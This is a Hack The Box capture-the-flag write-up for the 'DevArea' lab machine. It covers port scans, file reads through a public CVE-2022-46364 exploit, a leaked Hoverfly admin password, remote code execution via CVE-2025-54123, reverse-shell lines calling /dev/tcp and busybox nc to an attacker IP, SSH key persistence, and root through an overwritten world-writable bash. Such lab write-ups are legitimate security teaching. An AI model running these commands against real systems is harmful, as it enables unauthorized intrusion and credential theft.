---
title: "HTB DevArea Writeup"
description: First, we notice that the server has a FTP service that allows anonymous logins and 2 web service ports. From the FTP server, we can retrieve a JAR file that exposes the source code of the website. We detect that the version of CXF in use is vulnerable to CVE-2022-46364. By listing the command lines, we can retrieve the credentials for the Hoverfly application. WIth valid credentials, we can achieve RCE with CVE-2025-54123. To escalate privilege, we notice that bash is writable and one of the scripts that you can run as root does not specify the full path to bash binary. By replacing the bash with a script, we can get a root shell.
date: 2026-11-30T08:01:37-05:00
image: 1.png
tags:
    - HTB
categories:
    - htb-writeups
comments: false
---

## Preliminary Scan
1. All TCP port scan
```sh
sudo nmap -Pn 10.129.68.70 -sS -p- --min-rate 5000 -oN nmap/allTcpPortScan.nmap 
```
Output:
```
Starting Nmap 7.95 ( https://nmap.org ) at 2026-03-29 02:47 EDT
Nmap scan report for 10.129.68.70
Host is up (0.11s latency).
Not shown: 65529 closed tcp ports (reset)
PORT     STATE SERVICE
21/tcp   open  ftp
22/tcp   open  ssh
80/tcp   open  http
8080/tcp open  http-proxy
8500/tcp open  fmtp
8888/tcp open  sun-answerbook

Nmap done: 1 IP address (1 host up) scanned in 18.78 seconds
```
2. All UDP port scan
```
Host is up (0.12s latency).
All 65535 scanned ports on 10.129.68.70 are in ignored states.
Not shown: 65384 open|filtered udp ports (no-response), 151 closed udp ports (port-unreach)

Nmap done: 1 IP address (1 host up) scanned in 145.95 seconds
```
3. Script and version scan
```
# Nmap 7.95 scan initiated Sun Mar 29 02:53:12 2026 as: /usr/lib/nmap/nmap -Pn -sCV -p21,22,80,8080,8500,8888 --min-rate 20000 -oN nmap/scriptVersionScan.nmap 10.129.68.70
Nmap scan report for 10.129.68.70
Host is up (0.18s latency).

PORT     STATE SERVICE VERSION
21/tcp   open  ftp     vsftpd 3.0.5
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to ::ffff:10.10.14.23
|      Logged in as ftp
|      TYPE: ASCII
|      No session bandwidth limit
|      Session timeout in seconds is 300
|      Control connection is plain text
|      Data connections will be plain text
|      At session startup, client count was 2
|      vsFTPd 3.0.5 - secure, fast, stable
|_End of status
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 pub
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.15 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 83:13:6b:a1:9b:28:fd:bd:5d:2b:ee:03:be:9c:8d:82 (ECDSA)
|_  256 0a:86:fa:65:d1:20:b4:3a:57:13:d1:1a:c2:de:52:78 (ED25519)
80/tcp   open  http    Apache httpd 2.4.58
|_http-server-header: Apache/2.4.58 (Ubuntu)
|_http-title: Did not follow redirect to http://devarea.htb/
8080/tcp open  http    Jetty 9.4.27.v20200227
|_http-server-header: Jetty(9.4.27.v20200227)
|_http-title: Error 404 Not Found
8500/tcp open  http    Golang net/http server
| fingerprint-strings: 
|   FourOhFourRequest: 
|     HTTP/1.0 500 Internal Server Error
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 29 Mar 2026 06:55:59 GMT
|     Content-Length: 64
|     This is a proxy server. Does not respond to non-proxy requests.
|   GenericLines, Help, LPDString, RTSPRequest, SIPOptions, SSLSessionReq, Socks5: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest, HTTPOptions: 
|     HTTP/1.0 500 Internal Server Error
|     Content-Type: text/plain; charset=utf-8
|     X-Content-Type-Options: nosniff
|     Date: Sun, 29 Mar 2026 06:55:42 GMT
|     Content-Length: 64
|_    This is a proxy server. Does not respond to non-proxy requests.
|_http-title: Site doesn't have a title (text/plain; charset=utf-8).
8888/tcp open  http    Golang net/http server (Go-IPFS json-rpc or InfluxDB API)
|_http-title: Hoverfly Dashboard

```
4. FTP allows anonymous logins
```
ftp> ls -la
229 Entering Extended Passive Mode (|||41038|)
150 Here comes the directory listing.
drwxr-xr-x    3 ftp      ftp          4096 Sep 22  2025 .
drwxr-xr-x    3 ftp      ftp          4096 Sep 22  2025 ..
drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 pub
226 Directory send OK.
ftp> cd pub
250 Directory successfully changed.
ftp> ls -la
229 Entering Extended Passive Mode (|||43942|)
150 Here comes the directory listing.
drwxr-xr-x    2 ftp      ftp          4096 Sep 22  2025 .
drwxr-xr-x    3 ftp      ftp          4096 Sep 22  2025 ..
-rw-r--r--    1 ftp      ftp       6445030 Sep 22  2025 employee-service.jar
226 Directory send OK.
```
5. Decompile it with `jd-gui`. It is the source code for devarea.htb
![htb-devarea1.png](htb-devarea1.png)
## Web Application Research
### Port 80
1. Fuzz for virtual hosts
```
ffuf -w /opt/SecLists/Discovery/DNS/subdomains-top1million-5000.txt:FUZZ -u http://devarea.htb -H 'Host: FUZZ.devarea.htb' -ic -o fuzzing/devarea.htb_vhost_fuzz.txt -fw 18
```
Output:
- Nothing
```
ffuf -w /opt/SecLists/Discovery/Web-Content/common.txt:FUZZ -u http://devarea.htb/FUZZ -ic -o fuzzing/devarea.htb_file_fuzz_common.txt
```
Output:
```
.hta                    [Status: 403, Size: 276, Words: 20, Lines: 10, Duration: 104ms]
.htaccess               [Status: 403, Size: 276, Words: 20, Lines: 10, Duration: 105ms]
.htpasswd               [Status: 403, Size: 276, Words: 20, Lines: 10, Duration: 107ms]
assets                  [Status: 301, Size: 311, Words: 20, Lines: 10, Duration: 115ms]
index                   [Status: 200, Size: 22211, Words: 9908, Lines: 475, Duration: 105ms]
index.html              [Status: 200, Size: 22211, Words: 9908, Lines: 475, Duration: 107ms]
server-status           [Status: 403, Size: 276, Words: 20, Lines: 10, Duration: 109ms]
```
### Port 8888
1. Port 8888 is running Hoverfly
![htb-devarea2.png](htb-devarea2.png)
2. It is vulnerable to [CVE-2025-54376](https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-jxmr-2h4q-rhxp)
```
wscat -c ws://devarea.htb:8888/api/v2/ws/logs
```
Output:
```json
{
  "logs": [
    {
      "host": "0.0.0.0",
      "level": "info",
      "msg": "Listen on specific interface",
      "time": "2026-03-29T03:03:25Z"
    },
    {
      "level": "info",
      "msg": "Using memory backend",
      "time": "2026-03-29T03:03:25Z"
    },
    {
      "level": "info",
      "msg": "User added successfully",
      "time": "2026-03-29T03:03:26Z",
      "username": "admin"
    },
    {
      "level": "info",
      "msg": "Enabling proxy authentication",
      "time": "2026-03-29T03:03:26Z"
    },
    {
      "Destination": ".",
      "Mode": "simulate",
      "ProxyPort": "8500",
      "level": "info",
      "msg": "Proxy prepared...",
      "time": "2026-03-29T03:03:26Z"
    },
    {
      "destination": ".",
      "level": "info",
      "mode": "simulate",
      "msg": "current proxy configuration",
      "port": "8500",
      "time": "2026-03-29T03:03:26Z"
    },
    {
      "level": "info",
      "msg": "serving proxy",
      "time": "2026-03-29T03:03:26Z"
    },
    {
      "AdminPort": "8888",
      "level": "info",
      "msg": "Admin interface is starting...",
      "time": "2026-03-29T03:03:26Z"
    },
    {
      "error": "key \"admin'-- -\" not found \n",
      "level": "error",
      "msg": "error while getting user",
      "time": "2026-03-29T07:35:01Z",
      "username": "admin'-- -"
    }
  ]
}
```
3. Not vulnerable to another vuln https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-r4h8-hfp2-ggmf
```http
PUT /api/v2/hoverfly/middleware HTTP/1.1

Host: devarea.htb:8888

Connection: keep-alive

Content-Type: application/json

Content-Length: 38



{"binary":"/bin/sh","script":"whoami"}
```
### Port 8080
1. There is a WSDL on `http://devarea.htb:8080/employeeservice?wsdl`. WSDL is a file that is used to describe the SOAP service.
![htb-devarea3.png](htb-devarea3.png)
![htb-devarea4.png](htb-devarea4.png)
2. To interact with the WSDL server,
```sh
curl -s -X POST \
  -H "Content-Type: text/xml; charset=utf-8" \
  -H "SOAPAction: \"\"" \
  --data '<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:tns="http://devarea.htb/">
    <soapenv:Header/>
    <soapenv:Body>
      <tns:submitReport>
        <arg0>
          <confidential>true</confidential>
          <content>Quarterly results summary...</content>
          <department>Finance</department>
          <employeeName>Jane Doe</employeeName>
        </arg0>
      </tns:submitReport>
    </soapenv:Body>
  </soapenv:Envelope>' \
  http://devarea.htb:8080/employeeservice -v
```
3. The source code for this server is exposed in the FTP server. The version cxf in use is vulnerable to CVE-2022-46364
```
grep version ./META-INF/maven/org.apache.cxf/cxf-core/pom.xml
<?xml version="1.0"?>
        <version>3.2.14</version>
```
4. There is a POC available online: https://github.com/cybermaksxx/CVE-2022-46364-Proof-of-the-concept/tree/main
```sh
python3 exploit.py -t http://devarea.htb:8080 -e "/employeeservice" -f "/proc/self/environ"
```
- Hmmm I feel like a script kiddie now
5. Somehow, it can list files too!
```sh
python3 exploit.py -t http://devarea.htb:8080 -e "/employeeservice" -f "/home/dev_ryan" | grep Content | awk '{print $10}' | cut -d "<" -f 1 | base64 -d     
```
Output:
```
.bash_history
.bash_logout
.bashrc
.cache
.local
.profile
.ssh
syswatch-v1.zip
user.txt
```
6. We can't read user.txt.
7. To download `syswatch-v1.zip`,
```sh
python3 exploit.py -t http://devarea.htb:8080 -e "/employeeservice" -f "/home/dev_ryan/syswatch-v1.zip" | grep Content | awk '{print $10}' | cut -d "<" -f 1 | base64 -d > syswatch-v1.zip
```
8. In order to run Hoverfly with authentication, we need to specify the creds as a command line argument.
First, we list out all the proc IDs
```sh
python3 exploit.py -t http://devarea.htb:8080 -e "/employeeservice" -f "/proc" | grep Content | awk '{print $10}' | cut -d "<" -f 1 | base64 -d > procs
```
Output:
```
head real_procs 
1
100
101
102
103
11
110
11097
112
113
```
Then, we read the command line arguments for each process.
```sh
for i in $(cat real_procs); do echo $i; python3 exploit.py -t http://devarea.htb:8080 -e "/employeeservice" -f "/proc/$i/cmdline" | grep Content | awk '{print $10}' | cut -d "<" -f 1 | base64 -d; done
```
Output:
```
00000000: 2f6f 7074 2f48 6f76 6572 466c 792f 686f  /opt/HoverFly/ho
00000010: 7665 7266 6c79 002d 6164 6400 2d75 7365  verfly.-add.-use
00000020: 726e 616d 6500 6164 6d69 6e00 2d70 6173  rname.admin.-pas
00000030: 7377 6f72 6400 4f37 494a 3237 4d79 7958  sword.O7IJ27MyyX
00000040: 6955 002d 6c69 7374 656e 2d6f 6e2d 686f  iU.-listen-on-ho
00000050: 7374 0030 2e30 2e30 2e30 00              st.0.0.0.0.
```
9. After login, we can leverage [CVE-2025-54123](https://github.com/SpectoLabs/hoverfly/security/advisories/GHSA-r4h8-hfp2-ggmf) 
```http
PUT /api/v2/hoverfly/middleware HTTP/1.1
Authorization: Bearer eyJhbG<SNIP>9ceptQ

{    "binary": "/bin/bash",    "script": "whoami"}
```
Output:
```
{"error":"Failed to unmarshal JSON from middleware\nCommand: /bin/bash /tmp/hoverfly/hoverfly_1945263529\ninvalid character 'd' looking for beginning of value\n\nSTDIN:\n{\"response\":{\"status\":200,\"body\":\"ok\",\"encodedBody\":false,\"headers\":{\"test_header\":[\"true\"]}},\"request\":{\"path\":\"/\",\"method\":\"GET\",\"destination\":\"www.test.com\",\"scheme\":\"\",\"query\":\"\",\"formData\":null,\"body\":\"\",\"headers\":{\"test_header\":[\"true\"]}}}\n\nSTDOUT:\ndev_ryan\n"}
```
10. To get reverse shell,
```http
PUT /api/v2/hoverfly/middleware HTTP/1.1
Authorization: Bearer eyJh<snip>2PEnW9ceptQ

{    "binary": "/bin/bash",    "script": "bash -c 'bash -i >& /dev/tcp/10.10.14.23/9999 0>&1'"}
```
Output:
```
nc -lvnp 9999    
listening on [any] 9999 ...
connect to [10.10.14.23] from (UNKNOWN) [10.129.73.157] 54180
bash: cannot set terminal process group (1392): Inappropriate ioctl for device
bash: no job control in this shell
dev_ryan@devarea:/opt/HoverFly$ 
```
## Shell as dev_ryan
1. To upgrade tty shell,
Use script to spawn a tty
```sh
script -qc /bin/bash /dev/null
```
Background the shell. `CTRL+Z`
On your machine,
```sh
stty raw -echo; fg
```
Then, press enter twice
2. Insert our public SSH key into `.ssh/authorized_keys`
```sh
echo "ssh-rsa AAAAB3<snip>vmw== kali@kali" > ~/.ssh/authorized_keys
```
3. Perform local port forward
```sh
ssh -L 7777:localhost:7777 dev_ryan@devarea.htb
```
4. Sudo privileges
```sh
sudo -l
```
Output:
```
Matching Defaults entries for dev_ryan on devarea:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User dev_ryan may run the following commands on devarea:
    (root) NOPASSWD: /opt/syswatch/syswatch.sh, !/opt/syswatch/syswatch.sh web-stop, !/opt/syswatch/syswatch.sh web-restart
```
5. Listening TCP ports
```sh
ss -tlnp
```
Output:
```
State           Recv-Q          Send-Q                    Local Address:Port                     Peer Address:Port          Process                                      
LISTEN          0               100                           127.0.0.1:25                            0.0.0.0:*                                                          
LISTEN          0               4096                            0.0.0.0:22                            0.0.0.0:*                                                          
LISTEN          0               511                             0.0.0.0:80                            0.0.0.0:*                                                          
LISTEN          0               4096                      127.0.0.53%lo:53                            0.0.0.0:*                                                          
LISTEN          0               4096                         127.0.0.54:53                            0.0.0.0:*                                                          
LISTEN          0               128                           127.0.0.1:7777                          0.0.0.0:*                                                          
LISTEN          0               50                                    *:8080                                *:*              users:(("java",pid=1385,fd=26))             
LISTEN          0               32                                    *:21                                  *:*                                                          
LISTEN          0               4096                               [::]:22                               [::]:*                                                          
LISTEN          0               4096                                  *:8500                                *:*              users:(("hoverfly",pid=1392,fd=5))          
LISTEN          0               100                               [::1]:25                               [::]:*                                                          
LISTEN          0               4096                                  *:8888                                *:*              users:(("hoverfly",pid=1392,fd=6)) 
```
6. In the syswatch zip file, there is a SQLite3 database
```sh
sqlite3 /syswatch/syswatch_gui/syswatch.db
```
Output:
```
sqlite> .dump
PRAGMA foreign_keys=OFF;
BEGIN TRANSACTION;
CREATE TABLE users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT UNIQUE NOT NULL, password_hash TEXT NOT NULL);
INSERT INTO users VALUES(1,'admin','scrypt:32768:8:1$IyKfiteB3TNFK6Hv$a0<SNIP>cb70');
DELETE FROM sqlite_sequence;
INSERT INTO sqlite_sequence VALUES('users',1);
COMMIT;
```
7. I know the hash mode is 8900. However, cannot make the hash suitable for cracking
8. In `syswatch.sh`, bash is being run without specifying the full path
```sh
execute_plugin() {
    local plugin="$1"; shift
    if [[ ! $plugin =~ $SAFE_PLUGIN_REGEX ]]; then
        echo "Invalid plugin name" >&2
        return 1
    fi
    local fullpath="$PLUGIN_DIR/$plugin"
    [ ! -f "$fullpath" ] && echo "Plugin not found: $plugin" >&2 && return 1
    log_message "Executing plugin: $plugin $*"
    local run_root=0
    for p in "${RUN_AS_ROOT_PLUGINS[@]}"; do
        if [ "$plugin" = "$p" ]; then
            run_root=1
            break
        fi
    done
    if [ "$run_root" -eq 1 ]; then
        bash "$fullpath" "$@"
    else
        runuser -u "$SYSWATCH_USER" -- bash "$fullpath" "$@"
    fi
}
```
9. The bash file in `/usr/bin` is world writeable
```
ls -la /usr/bin/bash
-rwxrwxrwx 1 root root 1446024 Mar 31  2024 /usr/bin/bash
```
10. First, create a new reverse shell with `bash`
Identify all the processes that are using bash
```
$ lsof /usr/bin/bash
COMMAND   PID     USER  FD   TYPE DEVICE SIZE/OFF NODE NAME
bash    58854 dev_ryan txt    REG  252,0  1446024  511 /usr/bin/bash
bash    58858 dev_ryan txt    REG  252,0  1446024  511 /usr/bin/bash
bash    58862 dev_ryan txt    REG  252,0  1446024  511 /usr/bin/bash
bash    72128 dev_ryan txt    REG  252,0  1446024  511 /usr/bin/bash
bash    72129 dev_ryan txt    REG  252,0  1446024  511 /usr/bin/bash
```
Kill those processes
```
$ kill 58854
$ kill 58858
$ kill 58862
$ kill 72128
$ kill 72129
```
Copy `/tmp/bash` to `/usr/bin/bash`
```
/usr/bin/sh -c "cp /tmp/bash /usr/bin/bash"
```
Contents of `/tmp/bash`
```sh
#!/bin/sh

ping 10.10.14.23 -c 4
```
To execute,
```sh
sudo /opt/syswatch/syswatch.sh plugin log_monitor.sh
```
12. To get a shell, create a new `/tmp/bash`
```sh
#!/bin/sh
busybox nc 10.10.14.23 9998 -e sh
```
You may have to reuse the actual bash binary.
```
/usr/bin/sh -c "cp /tmp/bash.bak /usr/bin/bash"
```
To execute,
```
sudo /opt/syswatch/syswatch.sh plugin log_monitor.sh
```
Output:
```
nc -lvnp 9998
listening on [any] 9998 ...
connect to [10.10.14.23] from (UNKNOWN) [10.129.73.157] 55092
id
uid=0(root) gid=0(root) groups=0(root)
```
- Yay